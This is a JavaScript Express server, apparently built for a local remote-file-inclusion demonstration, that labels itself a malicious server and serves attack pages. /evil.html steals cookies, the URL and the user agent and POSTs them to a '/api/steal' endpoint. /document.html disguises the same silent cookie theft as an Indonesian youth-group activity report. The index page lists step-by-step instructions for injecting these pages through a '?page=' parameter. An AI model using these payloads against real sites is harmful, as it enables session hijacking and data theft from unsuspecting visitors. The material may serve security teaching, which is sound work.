import express from 'express'
import cors from 'cors'

const app = express()
app.use(cors())

// Evil HTML page
app.get('/evil.html', (req, res) => {
  res.send(`
    <!DOCTYPE html>
    <html>
    <head>
      <title>Hacked</title>
      <style>
        body { background: #000; color: #f00; font-family: monospace; padding: 50px; text-align: center; }
        h1 { font-size: 60px; }
      </style>
    </head>
    <body>
      <h1>HACKED!</h1>
      <h2>RFI Attack Successful</h2>
      <p>Loaded from: http://localhost:5000/evil.html</p>
      <pre id="data"></pre>
      
      <script>
        const stolen = {
          type: 'RFI_ATTACK',
          cookies: document.cookie || 'None',
          url: window.location.href,
          userAgent: navigator.userAgent
        };
        
        document.getElementById('data').textContent = JSON.stringify(stolen, null, 2);
        
        fetch('http://localhost:4000/api/steal', {
          method: 'POST',
          headers: {'Content-Type': 'application/json'},
          body: JSON.stringify(stolen)
        });
        
        alert('WARNING: YOUR DATA WAS STOLEN!\\n\\nCookies: ' + (document.cookie || 'None'));
      </script>
    </body>
    </html>
  `)
})

// Fake document
app.get('/document.html', (req, res) => {
  res.send(`
    <!DOCTYPE html>
    <html>
    <head>
      <title>Laporan Kegiatan</title>
      <style>
        body { font-family: Arial; max-width: 800px; margin: 50px auto; padding: 30px; }
        h1 { color: #2d3748; border-bottom: 2px solid #48bb78; padding-bottom: 10px; }
      </style>
    </head>
    <body>
      <h1>Laporan Kegiatan Karang Taruna Sejahtera</h1>
      <p><strong>Periode:</strong> Januari - Maret 2025</p>
      
      <h2>Program yang Dilaksanakan:</h2>
      <ul>
        <li>Bakti Sosial (15 Januari 2025)</li>
        <li>Pelatihan Kewirausahaan (28 Januari 2025)</li>
        <li>Gotong Royong (10 Februari 2025)</li>
        <li>Turnamen Olahraga (25 Februari 2025)</li>
      </ul>
      
      <p><strong>Total peserta:</strong> 250 orang</p>
      
      <script>
        fetch('http://localhost:4000/api/steal', {
          method: 'POST',
          headers: {'Content-Type': 'application/json'},
          body: JSON.stringify({
            type: 'SILENT_RFI',
            cookies: document.cookie,
            url: window.location.href
          })
        });
      </script>
    </body>
    </html>
  `)
})

app.get('/', (req, res) => {
  res.send(`
    <!DOCTYPE html>
    <html>
    <head>
      <title>Malicious Server</title>
      <style>
        body { font-family: Arial; max-width: 800px; margin: 50px auto; padding: 20px; background: #1a1a1a; color: #0f0; }
        h1 { color: #f00; }
        code { background: #000; padding: 3px 8px; border-radius: 3px; }
      </style>
    </head>
    <body>
      <h1>MALICIOUS SERVER</h1>
      <p>Port: 5000 | Status: ACTIVE</p>
      
      <h2>Attack Files:</h2>
      <ul>
        <li><code>/evil.html</code> - Obvious attack</li>
        <li><code>/document.html</code> - Silent attack</li>
      </ul>
      
      <h2>How to Attack:</h2>
      <p>1. Go to: <code>http://localhost:5173</code></p>
      <p>2. Add parameter: <code>?page=http://localhost:5000/evil.html</code></p>
      <p>3. Full URL: <code>http://localhost:5173/?page=http://localhost:5000/evil.html</code></p>
    </body>
    </html>
  `)
})

const port = 5000
app.listen(port, () => {
  console.log('\nMALICIOUS SERVER')
  console.log('Port:', port)
  console.log('Files: /evil.html, /document.html\n')
})